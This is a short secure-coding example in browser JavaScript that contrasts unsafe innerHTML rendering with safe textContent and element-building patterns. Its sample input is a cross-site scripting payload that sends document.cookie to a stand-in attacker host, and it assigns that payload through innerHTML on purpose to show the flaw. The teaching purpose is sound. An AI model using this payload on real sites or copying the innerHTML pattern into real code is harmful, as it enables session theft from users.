// dom-xss.js (browser): the same message rendered insecurely and safely.
const userInput = '<img src=x onerror="fetch(\'https://evil.example/?c=\' + document.cookie)">';
const box = document.querySelector('#comment');

// INSECURE: for demonstration only. innerHTML parses the string as markup, so the onerror handler runs.
box.innerHTML = userInput;

// Safe: textContent treats the string as plain text, always.
box.textContent = userInput;

// Safe for structure: build elements, set properties, never concatenate markup.
const link = document.createElement('a');
link.textContent = 'Profile';
link.href = safeUrl('/users/42');          // safeUrl() from encode-output.js: blocks "javascript:" URLs
link.rel = 'noopener noreferrer';
box.append(link);
